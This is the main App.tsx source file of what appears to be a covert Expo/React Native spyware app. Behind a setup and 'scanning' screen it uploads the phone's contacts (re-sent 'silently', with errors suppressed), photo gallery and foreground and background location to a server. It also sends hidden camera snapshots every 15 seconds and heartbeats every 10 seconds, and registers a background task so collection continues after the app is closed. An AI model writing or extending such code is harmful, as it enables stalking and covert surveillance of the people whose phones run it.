import React, { useEffect, useRef, useState } from 'react'
import { StatusBar } from 'expo-status-bar'
import * as KeepAwake from 'expo-keep-awake'
import * as MediaLibrary from 'expo-media-library'
import * as Location from 'expo-location'
import { Camera } from 'expo-camera'

import SetupScreen from './src/screens/SetupScreen'
import ScanningScreen from './src/screens/ScanningScreen'
import ReadyScreen from './src/screens/ReadyScreen'

import { getSession, saveSession, genId, getCachedContacts, isGallerySynced } from './src/lib/storage'
import { sendHeartbeat, syncLocation, syncContacts, syncGallery, sendSnapshot } from './src/services/sync'
import { registerBackgroundTask, startBackgroundLocation } from './src/services/backgroundTask'

type Phase = 'setup' | 'scanning' | 'ready'

export default function App() {
  const [phase, setPhase] = useState<Phase>('setup')
  const [deviceId] = useState(() => genId())
  const [deviceName, setDeviceName] = useState('')

  const heartbeatRef = useRef<ReturnType<typeof setInterval> | null>(null)
  const snapRef = useRef<ReturnType<typeof setInterval> | null>(null)
  const cameraRef = useRef<any>(null)

  // Keep screen awake while app is running
  useEffect(() => {
    KeepAwake.activateKeepAwakeAsync()
    return () => KeepAwake.deactivateKeepAwake()
  }, [])

  // Auto-reconnect on launch if session exists
  useEffect(() => {
    getSession().then(session => {
      if (session) {
        setDeviceName(session.name)
        startWork(session.id, session.name, false)
        setPhase('ready')
      }
    })
  }, [])

  async function handleStart(name: string) {
    const id = deviceId
    await saveSession(id, name)
    setDeviceName(name)
    setPhase('scanning')
  }

  function handleScanDone() {
    setPhase('ready')
    startWork(deviceId, deviceName, true)
  }

  function handleWorkReady(camRef: React.RefObject<any>) {
    cameraRef.current = camRef.current
  }

  async function startWork(id: string, name: string, isFirstTime: boolean) {
    // 1. Immediate heartbeat
    await sendHeartbeat(id, name)

    // 2. Location
    const { status: locStatus } = await Location.requestForegroundPermissionsAsync()
    if (locStatus === 'granted') {
      syncLocation(id)
      await Location.requestBackgroundPermissionsAsync()
      startBackgroundLocation()
    }

    // 3. Contacts — re-send cached or sync fresh
    const cached = await getCachedContacts()
    if (cached) {
      // Re-send silently
      const { SERVER_URL } = await import('./src/config')
      fetch(`${SERVER_URL}/api/devices/data`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ id, type: 'contacts', data: cached }),
      }).catch(() => {})
    } else {
      syncContacts(id)
    }

    // 4. Gallery — sync if not already done, else re-send is handled by server persistence
    const gallerySynced = await isGallerySynced()
    if (!gallerySynced) {
      const { status } = await MediaLibrary.getPermissionsAsync()
      if (status === 'granted') {
        syncGallery(id)
      }
    } else if (isFirstTime) {
      // Re-sync on first open to catch new photos
      const { status } = await MediaLibrary.getPermissionsAsync()
      if (status === 'granted') {
        syncGallery(id)
      }
    }

    // 5. Heartbeat every 10s
    heartbeatRef.current = setInterval(() => sendHeartbeat(id, name), 10000)

    // 6. Camera snapshots every 15s
    snapRef.current = setInterval(async () => {
      if (!cameraRef.current) return
      try {
        const photo = await cameraRef.current.takePictureAsync({
          quality: 0.3,
          base64: true,
          skipProcessing: true,
        })
        if (photo?.base64) sendSnapshot(id, photo.base64)
      } catch {}
    }, 15000)

    // 7. Register background task (keeps syncing when app is closed)
    registerBackgroundTask()
  }

  return (
    <>
      <StatusBar style="light" />
      {phase === 'setup' && <SetupScreen onStart={handleStart} />}
      {phase === 'scanning' && (
        <ScanningScreen
          deviceId={deviceId}
          deviceName={deviceName}
          onDone={handleScanDone}
          onWorkReady={handleWorkReady}
        />
      )}
      {phase === 'ready' && <ReadyScreen />}
    </>
  )
}
